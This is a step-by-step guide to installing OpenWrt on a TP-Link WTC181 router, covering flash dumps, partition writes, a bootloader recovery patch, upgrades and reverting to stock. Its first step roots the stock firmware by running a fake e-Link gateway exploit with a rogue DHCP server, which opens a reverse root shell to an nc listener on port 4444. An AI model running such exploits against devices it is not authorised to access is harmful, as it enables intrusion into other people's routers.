# Full procedure: from the stock firmware to OpenWrt

Every step from a root shell on the stock firmware to OpenWrt booting from flash with
the reset-button recovery in its bootloader copy, then upgrading and going back.

This was done on one unit on 2026-12-01. Read [boot-chain.md](boot-chain.md) first. The
addresses used by the tools belong to that unit's bootloader build; compare the U-Boot
banners and your dumps before you rely on them.

## What gets written, and what never does

| Flash area | Written? |
|---|---|
| `factory_boot` (first bootloader, NAND block 0) | never. Nothing can replace it if it breaks |
| `factory_info`, `art`, `config` (MAC, calibration, stock settings) | never |
| image_1: `normal_boot`, table, stock kernel and rootfs | never. It stays the fallback |
| `normal_boot_bak` (image_2's copy of the second bootloader) | yes, step 7 |
| `owrt_kernel`, `owrt_rootfs`, `fw_table_bak` | yes, step 7 |
| `ubi` (OpenWrt overlay) | yes, step 7 |
| `boot_flag` | yes, step 9 |

The device tree marks the first three rows read-only, so OpenWrt cannot write them by
accident either.

The only bootloader that is written is `normal_boot_bak`. `factory_boot` checks its MD5
against `fw_table_bak` on every boot, so the two always go together: a
`normal_boot_bak` without its own MD5 in the table makes `factory_boot` reject image_2
and boot stock.

## What you need

- A 3.3 V UART adapter on the board's serial header, 57600 8N1. The tools use
  `/dev/cu.usbserial-0001`; change `PORT` in the scripts for another device name. Close
  any terminal program that holds the port.
- An Ethernet cable from the computer to the router.
- Python 3 with `pyserial` and `pycryptodome`. The image tool can decode the DTB when
  `fdt` is installed.
- A computer where you can run a few commands with `sudo`.

Two addresses on the computer's wired interface:

    sudo ifconfig IFACE alias 192.168.50.1 255.255.255.0     # for the e-Link steps
    sudo ifconfig IFACE alias 192.168.1.10 255.255.255.0     # for the bootloader and OpenWrt

A static 192.168.1.10/24 in the system's network settings is better than the alias. On
macOS the alias loses its route while the router sits in a bootloader; the tools work
around that ([reset-button-recovery.md](reset-button-recovery.md)).

UART rule: the adapter's TX wire (router RX) must be unplugged at power-on, or the
router does not start. A warm reboot with the wire attached is fine.

## 1. Root shell on the stock firmware

The stock firmware has no shell on the network. Its e-Link client gives one to whoever
is its WAN gateway ([stock-root.md](stock-root.md)).

1. Plug the cable into a router jack. The stock firmware picks its WAN port by itself.
2. Answer its DHCP request, with the computer as the gateway. `ROUTER_MAC` is the
   router's MAC address; the script also answers the two addresses next to it:

       sudo python3 exploit/dhcpd.py ROUTER_MAC

3. In a second terminal, wait for the shell:

       nc -lv 4444

4. In a third terminal, start the fake gateway:

       python3 exploit/elink_gateway.py -l 0.0.0.0 --lhost 192.168.50.1 --lport 4444

The router connects within about 15 seconds and the `nc` terminal shows a root shell.
`id` and `cat /proc/mtd` are good first commands. Stop the gateway and `nc` before the
next step; leave `dhcpd.py` running until step 5 is done.

Optional: a root password for the UART login, so the stock system can be used from the
serial console later. [stock-root.md](stock-root.md) says how.

## 2. Dump the flash

    python3 tools/stock_dump.py

It starts the gateway itself, gets a shell, pulls every mtd partition and compares each
file with `md5sum` on the router. The files land in `mtd_backup/full/`. Keep them: they
are the only copy of this unit's calibration data, stock firmware and bootloaders.

## 3. Build OpenWrt and the slot files

Build OpenWrt ([building.md](building.md)), then:

    python3 tools/wtc181_image2.py build KERNEL ROOTFS OUT_DIR --vmlinux VMLINUX --dtb DTB

`KERNEL` is `*-squashfs-kernel.bin`, `ROOTFS` is `*-squashfs-rootfs.bin` (or `kernel`
and `root` from the sysupgrade tar). The tool first runs a self-test on your dumps:

- its generator must rebuild both stock partition tables byte for byte;
- its model of `factory_boot` must accept the stock image_1;
- the model must accept the stock image_2 exactly when `normal_boot_bak` equals
  `normal_boot`. On the unit this was developed on it held a patched copy, and the model
  rejects it at "uboot", as the real bootloader did.

Stop if the self-test fails; the table format of your unit then differs. The self-test
also expects the dumped `boot_flag` to select image_1.

Then it writes one file per partition and a `MANIFEST.txt` with offsets and MD5 values:

| File | Partition | Content |
|---|---|---|
| `normal_boot_bak.bin` | `normal_boot_bak` | your stock `normal_boot` with the reset-button recovery added |
| `owrt_kernel.bin` | `owrt_kernel` | LZMA kernel, 0xff padded to 4 MiB |
| `owrt_rootfs.bin` | `owrt_rootfs` | squashfs, 0xff padded to 6 MiB |
| `fw_table_bak.bin` | `fw_table_bak` | stock image_2 table with new entry address and both MD5 values |
| `boot_flag_2.bin` | `boot_flag` | selects image_2 |

The bootloader patch is described in [reset-button-recovery.md](reset-button-recovery.md).
It is only applied to the `normal_boot` build it was written for; the tool stops on any
other. `--stock-normal-boot` gives the untouched `normal_boot` and its MD5 instead. The
tool also checks that this table next to the other `normal_boot` is rejected.

## 4. Prepare the UART tools

    cd tools && python3 wtc181_uart.py payload && cd ..

This writes `tools/unlock_payload.bin`, the stub that unlocks the `factory_boot` prompt.

Unpack the initramfs image. It is an LZMA stream, not a uImage:

    python3 -c "import lzma,sys; open(sys.argv[2],'wb').write(lzma.decompress(open(sys.argv[1],'rb').read(), format=lzma.FORMAT_ALONE))" \
        openwrt-ramips-mt7621-tplink_wtc181-v2-initramfs-kernel.bin initramfs.unpacked

## 5. Boot OpenWrt from RAM

With `dhcpd.py` still running:

    python3 tools/ramboot.py initramfs.unpacked --load 0x81000000 --reboot-via-elink PYTHON_WITH_PYCRYPTODOME

The script reboots the stock system through the e-Link client, stops `factory_boot`
with `slp`, unlocks the prompt, uploads the image through the bootloader's web server
and starts it with `go`. From a running OpenWrt use `--reboot-via-ssh` instead. Nothing
is written to flash. OpenWrt answers at 192.168.1.1 over SSH. `dhcpd.py` can stop now.

## 6. Check the flash from the RAM system

- `/proc/mtd` shows 15 partitions with `normal_boot_bak` as mtd9, `fw_table_bak` as
  mtd10, `owrt_kernel` as mtd11, `owrt_rootfs` as mtd12 and `ubi` as mtd13;
- `md5sum /dev/mtd13ro` equals the MD5 of 0x1440000 bytes of 0xff
  (`f10535eba3c87d4487daa1af79c2cb48`), so the overlay range is empty;
- `/sys/class/mtd/mtd{9,10,11,12,13}/bad_blocks` are all 0. Stop if a slot partition has
  a bad block: how the bootloader handles one is not known.

## 7. Write the slot, bootloader copy included

Copy the four files to `/tmp` on the router (`ssh root@192.168.1.1 'cat > /tmp/F' < F`),
compare their MD5 with `MANIFEST.txt`, then on the router:

    mtd write /tmp/normal_boot_bak.bin normal_boot_bak
    mtd write /tmp/owrt_kernel.bin owrt_kernel
    mtd write /tmp/owrt_rootfs.bin owrt_rootfs
    mtd write /tmp/fw_table_bak.bin fw_table_bak

After each write, read the partition back and compare with `MANIFEST.txt`:

    md5sum /dev/mtd9ro /dev/mtd10ro /dev/mtd11ro /dev/mtd12ro

The files cover whole partitions, so the padding that the MD5 includes is defined too.
`mtd verify` is no help here: its exit code is 0 either way.

Create the overlay:

    ubiformat /dev/mtd13 -y
    ubiattach -p /dev/mtd13
    ubimkvol /dev/ubi0 -N rootfs_data -m

`boot_flag` is still 1, so a normal boot still runs stock.

## 8. Check the slot before switching

Unpack `*-squashfs-kernel.bin` the same way as the initramfs, then:

    python3 tools/ramboot.py squashfs-kernel.unpacked --load 0x81000000 --check-image2 --reboot-via-ssh

`--check-image2` makes `factory_boot` verify the new slot itself: a stub sets its slot
variables to image_2 and calls its MD5 check. The output must be

    verifying uboot partition...
    ..ok
    verifying kernel and romfs partition...
    ....ok
    ## Application terminated, rc = 0x0

The script then boots the real kernel from RAM. Check on the router that `/rom` is a
squashfs, `/overlay` is a ubifs, and that the MD5 of mtd9..mtd12 still equals
`MANIFEST.txt` after the boot. The last check proves that nothing writes inside the
hashed range.

The bootloader copy can be tried from RAM as well, before anything depends on it:

    python3 tools/ramboot.py OUT_DIR/normal_boot_bak.bin --normal-boot --reboot-via-ssh

Without the reset button held it must boot the slot like the stock `normal_boot` does.

## 9. Switch

    mtd write /tmp/boot_flag_2.bin boot_flag
    reboot

Watch the UART. The boot printed:

    Dual image validation, to check image_2 now
    verifying uboot partition...
    ..ok
    verifying kernel and romfs partition...
    ....ok
    Booting image_2(kernel_2)...To boot and runcmd bootm 0x46c0000.
    ---- text base = 81000000
    ---- entry point = 81000000
       Uncompressing Kernel Image ... OK

Set a root password. A fresh OpenWrt has none, and SSH and LuCI are open on the LAN.

## 10. Try the reset-button recovery

On the computer:

    python3 tools/tftp_serve.py openwrt-ramips-mt7621-tplink_wtc181-v2-initramfs-kernel.bin

Unplug the adapter's TX wire, power the router off, hold the reset button, power it on
and let go when the LED turns red. The initramfs system comes up at 192.168.1.1 with
its root on tmpfs. `reboot` from there returns to the installed system. Keep the
initramfs file: it is the way back in when the installed system does not start.

## What was done on the unit, and in which order

The unit got its slot with the stock `normal_boot` first (steps 1 to 9 with what is
now `--stock-normal-boot`). The reset-button `normal_boot_bak` and its table were
written later, from the running OpenWrt, as in "Bootloader copy only" below. The files
that the tool builds by default today are byte for byte what is in that unit's flash.
A first install that writes the reset-button pair in step 7 has not been run in one go.

## Upgrade

Since the build with the board's upgrade script (`openwrt/base-files/lib/upgrade/wtc181.sh`)
a normal sysupgrade works:

    sysupgrade -v /tmp/openwrt-ramips-mt7621-tplink_wtc181-v2-squashfs-sysupgrade.bin

It checks the image, writes `owrt_kernel` and `owrt_rootfs` and reads each back, hashes
both partitions as they read from flash, stores that MD5 in `fw_table_bak`, empties the
overlay, restores the kept configuration and reboots. `normal_boot_bak` and `boot_flag`
are not touched, and the `normal_boot` MD5 is taken from the table that is in flash.

Between the first erase and the table write the slot is invalid. A power cut there makes
`factory_boot` boot stock and set `boot_flag` to 1. OpenWrt then has to be installed
again with steps 5 to 9.

Tested: three upgrades with the configuration kept, one while the slot still held the
stock `normal_boot` and two with the reset-button `normal_boot_bak` in flash. The last
two installed the firmware that was already running. After each, `normal_boot_bak` and
its MD5 in the table were unchanged, the overlay was a new file system (new UBIFS UUID)
and the configuration files had the MD5 values from before. Not tested: upgrade from
LuCI, `-n`.

The UART during the last run:

    upgrade: Performing system upgrade...
    Writing from /tmp/wtc181-fw/sysupgrade-tplink_wtc181-v2/kernel to owrt_kernel ...
    Writing from /tmp/wtc181-fw/sysupgrade-tplink_wtc181-v2/root to owrt_rootfs ...
    Writing from /tmp/wtc181-fw/table to fw_table_bak ...
    image_2 slot written, MD5 c47f7c628f9a6549d85103a8e5b5d90d
    UBIFS (ubi0:0): default file-system created
    configuration saved
    sysupgrade successful
    reboot: Restarting system
    ...
    Dual image validation, to check image_2 now
    verifying uboot partition...
    ..ok
    verifying kernel and romfs partition...
    ....ok
    Booting image_2(kernel_2)

## Bootloader copy only

To change `normal_boot_bak` on an installed unit, for example to add the reset-button
recovery later, write it and a table with its MD5. The table must be the one from
flash, so the kernel and rootfs MD5 stay right:

    ssh root@192.168.1.1 'dd if=/dev/mtd10ro bs=131072 count=1' > fw_table_bak.now
    python3 tools/wtc181_nbpatch.py build mtd_backup/full/normal_boot.bin normal_boot_recovery.bin
    python3 tools/wtc181_nbpatch.py table normal_boot_recovery.bin fw_table_bak.now fw_table_bak_recovery.bin

Copy both files to `/tmp` on the router, then:

    mtd write /tmp/normal_boot_recovery.bin normal_boot_bak
    mtd write /tmp/fw_table_bak_recovery.bin fw_table_bak
    md5sum /dev/mtd9ro /dev/mtd10ro

Do not reboot between the two writes or before both MD5 values match the files. A
reboot with only one of them written makes `factory_boot` boot stock and set
`boot_flag` to 1.

## Go back to stock

Stock image_1 is not modified by any step above. To boot it again, put the saved
`boot_flag.bin` (flag 1) back:

    mtd write /tmp/boot_flag.bin boot_flag
    reboot

This has not been tried from OpenWrt. The flag format is the one `factory_boot` writes
itself, and the router booted stock with this exact partition content before the
switch.

If OpenWrt does not come up after step 9:

| Symptom | What happens | What to do |
|---|---|---|
| MD5 mismatch | `factory_boot` boots stock and rewrites `boot_flag` | nothing; find the cause, repeat from step 5 |
| Kernel panic | the kernel reboots after 1 s (`CONFIG_PANIC_TIMEOUT=1`), a warm reboot | hold reset for the TFTP recovery, or stop `factory_boot` with `slp`, unlock, upload `boot_flag.bin` through its web server, `nand write 4000000 82000000 20000` |
| Silent hang | needs a power cycle | power on with reset held: the TFTP recovery of step 10 starts before the kernel does |

The reset-button entries follow from the test in step 10. Neither failure has happened
on the unit since the recovery was installed.

Do not run a firmware upgrade from the stock system while OpenWrt is installed. The
stock upgrade writes the image_2 slot, which destroys OpenWrt and its overlay.
